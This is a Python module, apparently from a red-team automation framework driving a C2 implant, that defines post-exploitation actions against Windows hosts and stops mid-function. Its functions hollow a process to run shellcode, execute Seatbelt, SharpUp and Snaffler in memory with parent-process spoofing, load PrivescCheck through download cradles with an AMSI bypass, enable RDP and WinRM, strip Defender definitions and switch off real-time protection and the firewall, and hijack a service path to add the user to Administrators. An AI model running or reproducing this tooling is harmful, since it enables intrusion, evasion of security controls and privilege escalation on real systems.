"""
Execution operations: process hollowing, injection, and assembly execution.

Each public function is a standalone entry point callable from action_runner
via python_module command type.
"""

import base64
from pathlib import Path

from .base import (
    BaseOperation, save_loot_file, extract_download_data,
    execute_assembly_sacrificial, execute_assembly_inprocess,
    execute_long, sideload_with_params, upload_overwrite, get_target_obj,
    parse_process_params, parse_execute_params,
    parse_shellcode_params, resolve_shellcode_pid, resolve_ppid,
    _await_beacon_result,
)


async def run_hollow(op_id: str, session_id: str, params: dict):
    """Execute shellcode via EarlyBird process hollowing (hollow BOF).

    Parameters (from action template):
        process: Target process to hollow (e.g. WerFault.exe)
        shellcode_path: Local path to shellcode binary on operator machine
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    process = params.get("process", "WerFault.exe").strip()
    shellcode_path = params.get("shellcode_path", "").strip()

    if not shellcode_path:
        op.log("No shellcode path provided", level="error")
        return

    sc_path = Path(shellcode_path)
    if not sc_path.exists():
        op.log(f"Shellcode file not found: {sc_path}", level="error")
        return

    shellcode_data = sc_path.read_bytes()
    op.log(f"Loaded shellcode: {sc_path.name} ({len(shellcode_data)} bytes)")

    # Load the hollow BOF
    from .bof import call_bof, get_bof_path, BOFArgsBuffer

    bof_path = get_bof_path("hollow", session.arch)
    if bof_path is None:
        op.log(
            "hollow BOF not found -- install via: armory install hollow",
            level="error",
        )
        return

    bof_data = bof_path.read_bytes()

    # Pack BOF arguments: pe (string) + bin (data)
    args = BOFArgsBuffer()
    args.add_string(process)
    args.add_data(shellcode_data)

    op.log(f"[*] call_extension -- hollow {process} ({sc_path.name})")

    result = await call_bof(session, bof_data, entrypoint="go", bof_args=args.get_buffer())

    if result.Response and result.Response.Err:
        op.log(f"hollow BOF error: {result.Response.Err}", level="error")
        return

    output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
    if output.strip():
        local = save_loot_file(op.op_id, op.session_id, "hollow_output.txt", output.encode())
        op.store_loot(
            "execution",
            "hollow output",
            file_path=local,
            description=f"hollow {process} with {sc_path.name}",
            size_bytes=len(output),
        )
        op.log(f"Output:\n{output.strip()}")
    else:
        op.log("hollow executed (no output)")


async def run_seatbelt(op_id: str, session_id: str, params: dict):
    """Execute Seatbelt .NET assembly for host situational awareness.

    Parameters (from action template):
        system_info: Run -group=system -q
        user_info: Run -group=user -q
        interesting: Run ScheduledTasks PowerShellEvents LogonEvents ExplicitLogonEvents -q
        all_checks: Run -group=all
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    # Parse checkbox selections into Seatbelt argument strings
    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    runs = []
    if _is_checked(params.get("system_info", False)):
        runs.append(("-group=system -q", "system"))
    if _is_checked(params.get("user_info", False)):
        runs.append(("-group=user -q", "user"))
    if _is_checked(params.get("interesting", False)):
        runs.append(("ScheduledTasks PowerShellEvents LogonEvents ExplicitLogonEvents -q", "interesting"))
    if _is_checked(params.get("all_checks", False)):
        runs.append(("-group=all", "all"))

    if not runs:
        op.log("No Seatbelt checks selected", level="error")
        return

    # Locate the Seatbelt alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("seatbelt")
    if alias_path is None:
        op.log(
            "Seatbelt not found -- install via: armory install seatbelt",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded Seatbelt: {alias_path.name} ({len(assembly_data)} bytes)")

    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    for arguments, label in runs:
        op.log(f"[*] execute-assembly --in-process -- seatbelt {arguments}")

        try:
            result = await execute_assembly_inprocess(
                session,
                assembly=assembly_data,
                arguments=arguments,
                timeout=300,
                process=proc_cfg["process"],
                ppid=ppid,
                process_args=proc_cfg["process_args"],
            )

            if result.Response and result.Response.Err:
                op.log(f"Seatbelt ({label}) error: {result.Response.Err}", level="error")
                continue

            output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if output.strip():
                filename = f"seatbelt_{label}_output.txt"
                local = save_loot_file(op.op_id, op.session_id, filename, output.encode())
                op.store_loot(
                    "enumeration",
                    f"Seatbelt Results ({label})",
                    file_path=local,
                    description=f"Seatbelt {arguments}",
                    size_bytes=len(output),
                )
                op.log(f"Seatbelt ({label}) collected ({len(output)} bytes)")
            else:
                op.log(f"Seatbelt ({label}) executed (no output)")
        except Exception as e:
            op.log(f"Seatbelt ({label}) failed: {e}", level="error")


async def run_privesccheck(op_id: str, session_id: str, params: dict):
    """Execute PrivescCheck.ps1 via PowerShell cradle with HTML report download.

    Runs the cradle to load PrivescCheck into memory, then invokes the
    selected check mode with HTML report output.  The HTML report is
    downloaded as loot and cleaned up from the target.

    Parameters (from action template):
        cradle: PowerShell cradle command to load PrivescCheck.ps1
        standard: Run Invoke-PrivescCheck -Extended (HTML report)
        heavy: Run Invoke-PrivescCheck -Extended -Risky -Audit -Experimental (HTML report)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    cradle = params.get("cradle", "").strip()
    if not cradle:
        op.log("No PowerShell cradle provided", level="error")
        return

    runs = []
    if _is_checked(params.get("standard", False)):
        runs.append(("-Extended", "standard"))
    if _is_checked(params.get("heavy", False)):
        runs.append(("-Extended -Risky -Audit -Experimental", "heavy"))

    # No checkboxes = run basic Invoke-PrivescCheck
    if not runs:
        runs.append(("", "basic"))

    # Resolve execute config (ppid only for execute method)
    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])
    op.log(f"Execute config: PPID {exec_cfg['ppid']} -> {ppid or 'none'}")

    # -Report takes a prefix, PrivescCheck appends .html
    remote_report_prefix = r"C:\Windows\Temp\ns_privcheck"
    remote_report_html = remote_report_prefix + ".html"

    for flags, label in runs:
        # Build PS command matching the working CLI invocation
        invoke_part = "Invoke-PrivescCheck"
        if flags:
            invoke_part += f" {flags}"
        invoke_part += f" -Report {remote_report_prefix} -Format HTML"

        ps_cmd = f"{cradle}; {invoke_part}"
        op.log(f"[*] execute -- powershell.exe -NonInteractive -NoProfile -c <PrivescCheck {label}>")

        try:
            result = await execute_long(
                session,
                "powershell.exe",
                ["-NonInteractive", "-NoProfile", "-c", ps_cmd],
                output=True,
                timeout=900,
                ppid=ppid,
            )

            stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
            stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

            if stderr.strip():
                op.log(f"PrivescCheck ({label}) stderr: {stderr[:500]}", level="warn")

            # Save console output as text loot
            if stdout.strip():
                txt_file = f"privesccheck_{label}_output.txt"
                local_txt = save_loot_file(op.op_id, op.session_id, txt_file, stdout.encode())
                op.store_loot(
                    "enumeration",
                    f"PrivescCheck Console ({label})",
                    file_path=local_txt,
                    description=f"PrivescCheck {flags or 'basic'} console output",
                    size_bytes=len(stdout),
                )
                op.log(f"PrivescCheck ({label}) console output ({len(stdout)} bytes)")

            # Download the HTML report
            try:
                op.log(f"[*] download -- {remote_report_html}")
                dl = await session.download(remote_report_html)
                raw = extract_download_data(dl)
                if raw:
                    html_file = f"privesccheck_{label}_report.html"
                    local_html = save_loot_file(op.op_id, op.session_id, html_file, raw)
                    op.store_loot(
                        "enumeration",
                        f"PrivescCheck Report ({label})",
                        file_path=local_html,
                        description=f"PrivescCheck {flags or 'basic'} HTML report",
                        size_bytes=len(raw),
                    )
                    op.log(f"PrivescCheck ({label}) HTML report downloaded ({len(raw)} bytes)")
                else:
                    op.log(f"PrivescCheck ({label}) HTML report empty or not found", level="warn")
            except Exception as e:
                op.log(f"PrivescCheck ({label}) report download failed: {e}", level="warn")

            # Clean up remote report
            try:
                op.log(f"[*] rm -- {remote_report_html}")
                await session.rm(remote_report_html)
            except Exception:
                op.log(f"Could not clean up {remote_report_html}", level="debug")

        except Exception as e:
            op.log(f"PrivescCheck ({label}) failed: {e}", level="error")


async def run_privesccheck_sharpsh(op_id: str, session_id: str, params: dict):
    """Execute PrivescCheck.ps1 via sharpsh for AMSI/CLM bypass (in-memory).

    Parameters (from action template):
        script_url: URL hosting PrivescCheck.ps1
        standard: Run Invoke-PrivescCheck -Extended
        heavy: Run Invoke-PrivescCheck -Extended -Risky -Audit -Experimental
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    script_url = params.get("script_url", "").strip()
    if not script_url:
        op.log("No PrivescCheck.ps1 URL provided", level="error")
        return

    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    runs = []
    if _is_checked(params.get("standard", False)):
        runs.append(("-Extended", "standard"))
    if _is_checked(params.get("heavy", False)):
        runs.append(("-Extended -Risky -Audit -Experimental", "heavy"))

    # No checkboxes = run basic Invoke-PrivescCheck
    if not runs:
        runs.append(("", "basic"))

    # Locate the sharpsh alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpsh")
    if alias_path is None:
        op.log(
            "sharpsh not found -- install via: armory install sharpsh",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded sharpsh: {alias_path.name} ({len(assembly_data)} bytes)")

    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    op.log(f"Process config: {proc_cfg['process']} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    for flags, label in runs:
        invoke_cmd = "Invoke-PrivescCheck"
        if flags:
            invoke_cmd += f" {flags}"

        encoded_cmd = base64.b64encode(invoke_cmd.encode("utf-8")).decode("ascii")

        # sharpsh args: -u <url> -e -c <base64_command>
        arg_list = ["-u", script_url, "-e", "-c", encoded_cmd]
        op.log(f"[*] execute-assembly --in-process -- sharpsh -u {script_url} -e -c <{invoke_cmd}>")

        try:
            result = await execute_assembly_inprocess(
                session,
                assembly=assembly_data,
                arguments=arg_list,
                timeout=600,
                process=proc_cfg["process"],
                ppid=ppid,
                process_args=proc_cfg["process_args"],
            )

            if result.Response and result.Response.Err:
                op.log(f"PrivescCheck sharpsh ({label}) error: {result.Response.Err}", level="error")
                continue

            output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if output.strip():
                filename = f"privesccheck_sharpsh_{label}_output.txt"
                local = save_loot_file(op.op_id, op.session_id, filename, output.encode())
                op.store_loot(
                    "enumeration",
                    f"PrivescCheck Results (sharpsh {label})",
                    file_path=local,
                    description=f"PrivescCheck {flags or 'basic'} via sharpsh",
                    size_bytes=len(output),
                )
                op.log(f"PrivescCheck sharpsh ({label}) collected ({len(output)} bytes)")
            else:
                op.log(f"PrivescCheck sharpsh ({label}) executed (no output)")
        except Exception as e:
            op.log(f"PrivescCheck sharpsh ({label}) failed: {e}", level="error")


async def run_adpeas_cradle(op_id: str, session_id: str, params: dict):
    """Execute adPEAS via PowerShell cradle for AD enumeration.

    Parameters (from action template):
        cradle: PowerShell cradle command to load adPEAS.ps1
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    cradle = params.get("cradle", "").strip()
    if not cradle:
        op.log("No PowerShell cradle provided", level="error")
        return

    # Resolve execute config (ppid only for execute method)
    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])
    op.log(f"Execute config: PPID {exec_cfg['ppid']} -> {ppid or 'none'}")

    ps_cmd = f"{cradle}; Invoke-adPEAS"
    op.log("[*] execute -- powershell.exe -NonInteractive -NoProfile -c <adPEAS>")

    try:
        result = await execute_long(
            session,
            "powershell.exe",
            ["-NonInteractive", "-NoProfile", "-c", ps_cmd],
            output=True,
            timeout=900,
            ppid=ppid,
        )

        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        if stderr.strip():
            op.log(f"adPEAS stderr: {stderr[:500]}", level="warn")

        if stdout.strip():
            local = save_loot_file(op.op_id, op.session_id, "adpeas_output.txt", stdout.encode())
            op.store_loot(
                "enumeration",
                "adPEAS Results",
                file_path=local,
                description="adPEAS AD enumeration via cradle",
                size_bytes=len(stdout),
            )
            op.log(f"adPEAS output collected ({len(stdout)} bytes)")
        else:
            op.log("adPEAS produced no output", level="warn")
    except Exception as e:
        op.log(f"adPEAS failed: {e}", level="error")


async def run_enable_rdp(op_id: str, session_id: str, params: dict):
    """Enable Remote Desktop by setting the registry key and opening the firewall.

    Steps:
        1. registry write HKLM\\system\\CurrentControlSet\\Control\\Terminal Server
           fDenyTSConnections = 0 (DWORD)
        2. netsh advfirewall firewall set rule group='remote desktop' new enable=Yes
        3. (optional) Enable Restricted Admin mode via
           HKLM\\System\\CurrentControlSet\\Control\\Lsa\\DisableRestrictedAdmin = 0

    Parameters (from action template):
        restricted_admin: Enable Restricted Admin mode (checkbox)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    # Resolve execute config (ppid only for execute method)
    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])
    op.log(f"Execute config: PPID {exec_cfg['ppid']} -> {ppid or 'none'}")

    # Step 1: Disable fDenyTSConnections via registry
    reg_path = r"system\CurrentControlSet\Control\Terminal Server"
    reg_key = "fDenyTSConnections"
    op.log(f"[*] registry write -- HKLM\\{reg_path}\\{reg_key} = 0 (DWORD)")

    try:
        result = await session.registry_write(
            hive="HKLM",
            reg_path=reg_path,
            key=reg_key,
            hostname="",
            string_value="",
            byte_value=b"",
            dword_value=0,
            qword_value=0,
            reg_type=3,  # DWORD
        )
        if result.Response and result.Response.Err:
            op.log(f"Registry write error: {result.Response.Err}", level="error")
            return
        op.log("Registry write: fDenyTSConnections = 0")
    except Exception as e:
        op.log(f"Registry write failed: {e}", level="error")
        return

    # Step 2: Enable Remote Desktop firewall rule group
    fw_cmd = "netsh advfirewall firewall set rule group='remote desktop' new enable=Yes"
    op.log(f"[*] execute -- powershell.exe -NonInteractive -NoProfile -c {fw_cmd}")

    try:
        result = await execute_long(
            session,
            "powershell.exe",
            ["-NonInteractive", "-NoProfile", "-c", fw_cmd],
            output=True,
            timeout=30,
            ppid=ppid,
        )
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"netsh: {stdout.strip()}")
        if stderr.strip():
            op.log(f"netsh stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"Firewall rule failed: {e}", level="error")
        return

    op.log("RDP enabled: fDenyTSConnections=0, firewall rule group enabled")

    # Step 3 (optional): Enable Restricted Admin mode
    if _is_checked(params.get("restricted_admin", False)):
        lsa_path = r"System\CurrentControlSet\Control\Lsa"
        lsa_key = "DisableRestrictedAdmin"

        # Create the key first (may not exist)
        op.log(f"[*] registry create -- HKLM\\{lsa_path}\\{lsa_key}")
        try:
            result = await session.registry_create_key(
                hive="HKLM",
                reg_path=lsa_path,
                key=lsa_key,
                hostname="",
            )
            if result.Response and result.Response.Err:
                op.log(f"Registry create key error: {result.Response.Err}", level="warn")
        except Exception as e:
            op.log(f"Registry create key failed (may already exist): {e}", level="debug")

        # Write the DWORD value
        op.log(f"[*] registry write -- HKLM\\{lsa_path}\\{lsa_key} = 0 (DWORD)")
        try:
            result = await session.registry_write(
                hive="HKLM",
                reg_path=lsa_path,
                key=lsa_key,
                hostname="",
                string_value="",
                byte_value=b"",
                dword_value=0,
                qword_value=0,
                reg_type=3,  # DWORD
            )
            if result.Response and result.Response.Err:
                op.log(f"Registry write error: {result.Response.Err}", level="error")
                return
            op.log("Restricted Admin enabled: DisableRestrictedAdmin = 0")
        except Exception as e:
            op.log(f"Registry write failed: {e}", level="error")
            return


async def run_enable_winrm(op_id: str, session_id: str, params: dict):
    """Enable WinRM via sharpsh running Enable-PSRemoting -Force.

    Uses sharpsh to bypass AMSI/CLM and execute Enable-PSRemoting in-memory.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    # Locate the sharpsh alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpsh")
    if alias_path is None:
        op.log(
            "sharpsh not found -- install via: armory install sharpsh",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded sharpsh: {alias_path.name} ({len(assembly_data)} bytes)")

    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    invoke_cmd = "Enable-PSRemoting -Force"
    arg_list = ["-c", invoke_cmd]
    op.log(f"[*] execute-assembly --in-process -- sharpsh -c \"{invoke_cmd}\"")

    try:
        result = await execute_assembly_inprocess(
            session,
            assembly=assembly_data,
            arguments=arg_list,
            timeout=120,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Enable-PSRemoting error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            op.log(f"Output:\n{output.strip()}")
        op.log("WinRM enabled via Enable-PSRemoting -Force")
    except Exception as e:
        op.log(f"Enable-PSRemoting failed: {e}", level="error")


async def run_disable_defender(op_id: str, session_id: str, params: dict):
    """Disable Windows Defender and firewall via multiple techniques.

    Runs five steps sequentially:
      1. Remove Defender definitions via MpCmdRun.exe
      2. Registry: DisableRealtimeMonitoring
      3. Registry: DisableBehaviorMonitoring
      4. PowerShell Set-MpPreference via sharpsh (IPS, IOAV, real-time)
      5. Disable Windows Firewall via netsh
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    # ── Step 1: Remove Defender definitions ──
    mpcmd = r"C:\Program Files\Windows Defender\MpCmdRun.exe"
    step1_args = ["-removedefinitions", "-all"]
    op.log_cmd("execute", mpcmd, step1_args)
    try:
        result = await execute_long(session, mpcmd, step1_args, output=True, timeout=60, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"MpCmdRun: {stdout.strip()}")
        if stderr.strip():
            op.log(f"MpCmdRun stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"Remove definitions failed: {e}", level="error")

    # ── Step 2: Registry — DisableRealtimeMonitoring ──
    reg_exe = r"C:\Windows\System32\reg.exe"
    step2_args = [
        "ADD", r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender",
        "/v", "DisableRealtimeMonitoring", "/t", "REG_DWORD", "/d", "1", "/f",
    ]
    op.log_cmd("execute", reg_exe, step2_args)
    try:
        result = await execute_long(session, reg_exe, step2_args, output=True, timeout=30, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"REG DisableRealtimeMonitoring: {stdout.strip()}")
        if stderr.strip():
            op.log(f"REG stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"REG DisableRealtimeMonitoring failed: {e}", level="error")

    # ── Step 3: Registry — DisableBehaviorMonitoring ──
    step3_args = [
        "ADD", r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender",
        "/v", "DisableBehaviorMonitoring", "/t", "REG_DWORD", "/d", "1", "/f",
    ]
    op.log_cmd("execute", reg_exe, step3_args)
    try:
        result = await execute_long(session, reg_exe, step3_args, output=True, timeout=30, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"REG DisableBehaviorMonitoring: {stdout.strip()}")
        if stderr.strip():
            op.log(f"REG stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"REG DisableBehaviorMonitoring failed: {e}", level="error")

    # ── Step 4: Set-MpPreference via sharpsh ──
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpsh")
    if alias_path is None:
        op.log("sharpsh not found -- install via: armory install sharpsh (skipping Set-MpPreference)", level="warn")
    else:
        assembly_data = alias_path.read_bytes()
        op.log(f"Loaded sharpsh: {alias_path.name} ({len(assembly_data)} bytes)")

        invoke_cmd = (
            "Set-MpPreference "
            "-DisableIntrusionPreventionSystem $true "
            "-DisableIOAVProtection $true "
            "-DisableRealtimeMonitoring $true"
        )
        arg_list = ["-t", "20", "-c", invoke_cmd]
        op.log(f'[*] execute-assembly --in-process -- sharpsh -t 20 -c "{invoke_cmd}"')

        try:
            result = await execute_assembly_inprocess(
                session,
                assembly=assembly_data,
                arguments=arg_list,
                timeout=120,
                process=proc_cfg["process"],
                ppid=ppid,
                process_args=proc_cfg["process_args"],
            )

            if result.Response and result.Response.Err:
                op.log(f"Set-MpPreference error: {result.Response.Err}", level="error")
            else:
                output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
                if output.strip():
                    op.log(f"Set-MpPreference output:\n{output.strip()}")
        except Exception as e:
            op.log(f"Set-MpPreference failed: {e}", level="error")

    # ── Step 5: Disable Windows Firewall ──
    step5_args = ["/c", "NetSh Advfirewall set allprofiles state off"]
    op.log_cmd("execute", "cmd.exe", step5_args)
    try:
        result = await execute_long(session, "cmd.exe", step5_args, output=True, timeout=30, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"NetSh: {stdout.strip()}")
        if stderr.strip():
            op.log(f"NetSh stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"Disable firewall failed: {e}", level="error")

    op.log("Defender/firewall disable sequence complete")


async def run_service_privesc(op_id: str, session_id: str, params: dict):
    """Escalate privileges by hijacking a service binary path.

    Reconfigures a (typically low-privilege) Windows service to run
    ``net localgroup Administrators <user> /add`` as SYSTEM, sets it to
    auto-start, and triggers it.

    Parameters (from action template):
        service_name: Name of the Windows service to hijack (e.g. SNMPTRAP)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    service_name = params.get("service_name", "").strip()
    if not service_name:
        op.log("No service name provided", level="error")
        return

    # Resolve execute config (ppid only for execute method)
    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])
    op.log(f"Execute config: PPID {exec_cfg['ppid']} -> {ppid or 'none'}")

    # Get the current session username for the net localgroup command
    username = getattr(get_target_obj(session), "Username", "")
    if not username:
        op.log("Could not determine session username", level="error")
        return

    op.log(f"Target user: {username}")

    # Step 1: sc config <service> binPath= "net localgroup Administrators <user> /add"
    bin_path = f"net localgroup Administrators {username} /add"
    config_args = ["config", service_name, f"binPath= {bin_path}", "obj= NT AUTHORITY\\SYSTEM"]
    op.log_cmd("execute", "sc.exe", config_args)

    try:
        result = await execute_long(
            session, "sc.exe", config_args, output=True, timeout=30, ppid=ppid,
        )
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"sc config: {stdout.strip()}")
        if stderr.strip():
            op.log(f"sc config stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"sc config failed: {e}", level="error")
        return

    # Step 2: sc config <service> start= auto
    start_args = ["config", service_name, "start= auto"]
    op.log_cmd("execute", "sc.exe", start_args)

    try:
        result = await execute_long(
            session, "sc.exe", start_args, output=True, timeout=30, ppid=ppid,
        )
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"sc config start: {stdout.strip()}")
        if stderr.strip():
            op.log(f"sc config start stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"sc config start failed: {e}", level="error")
        return

    # Step 3: sc start <service>
    start_svc_args = ["start", service_name]
    op.log_cmd("execute", "sc.exe", start_svc_args)

    try:
        result = await execute_long(
            session, "sc.exe", start_svc_args, output=True, timeout=30, ppid=ppid,
        )
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"sc start: {stdout.strip()}")
        if stderr.strip():
            op.log(f"sc start stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"sc start failed: {e}", level="error")
        return

    op.log(f"Service '{service_name}' hijacked — {username} should now be in Administrators")


async def run_sharpup(op_id: str, session_id: str, params: dict):
    """Execute SharpUp .NET assembly for privilege escalation auditing.

    Parameters (from action template):
        arguments: Arguments to pass to SharpUp (default: "audit")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "audit").strip()

    # Locate the SharpUp alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpup")
    if alias_path is None:
        op.log(
            "SharpUp not found -- install via: armory install sharpup",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded SharpUp: {alias_path.name} ({len(assembly_data)} bytes)")
    op.log(f"[*] execute-assembly -- sharpup {arguments}")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )
    except Exception as e:
        op.log(f"SharpUp failed: {e}", level="error")
        return

    if result.Response and result.Response.Err:
        op.log(f"SharpUp error: {result.Response.Err}", level="error")
        return

    output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
    if output.strip():
        local = save_loot_file(op.op_id, op.session_id, "sharpup_output.txt", output.encode())
        op.store_loot(
            "enumeration",
            "SharpUp Results",
            file_path=local,
            description=f"SharpUp {arguments} output",
            size_bytes=len(output),
        )
        op.log(f"SharpUp Results collected ({len(output)} bytes)")
    else:
        op.log("SharpUp executed (no output)")


async def run_sa_whoami(op_id: str, session_id: str, params: dict):
    """Execute sa-whoami BOF to enumerate current user, groups, and privileges."""
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    from .bof import call_bof, get_bof_path

    bof_path = get_bof_path("sa-whoami", session.arch)
    if bof_path is None:
        op.log(
            "sa-whoami not found -- install via: armory install sa-whoami",
            level="error",
        )
        return

    bof_data = bof_path.read_bytes()
    op.log("[*] call_extension -- sa-whoami")

    result = await call_bof(session, bof_data, entrypoint="go")

    if result.Response and result.Response.Err:
        op.log(f"sa-whoami error: {result.Response.Err}", level="error")
        return

    output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
    if output.strip():
        local = save_loot_file(op.op_id, op.session_id, "sa_whoami_output.txt", output.encode())
        op.store_loot(
            "enumeration",
            "sa-whoami Results",
            file_path=local,
            description="Current user, groups, and token privileges",
            size_bytes=len(output),
        )
        op.log(f"sa-whoami Results collected ({len(output)} bytes)")
    else:
        op.log("sa-whoami executed (no output)")


async def run_snaffler(op_id: str, session_id: str, params: dict):
    """Execute Snaffler .NET assembly for file share and credential hunting.

    Parameters (from action template):
        filepath: Path to Snaffler.exe assembly
        arguments: Arguments to pass to Snaffler (default: "-s")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "-s").strip()
    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No Snaffler binary path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Snaffler binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded Snaffler: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    op.log(f"[*] execute-assembly -- snaffler {arguments}")

    try:
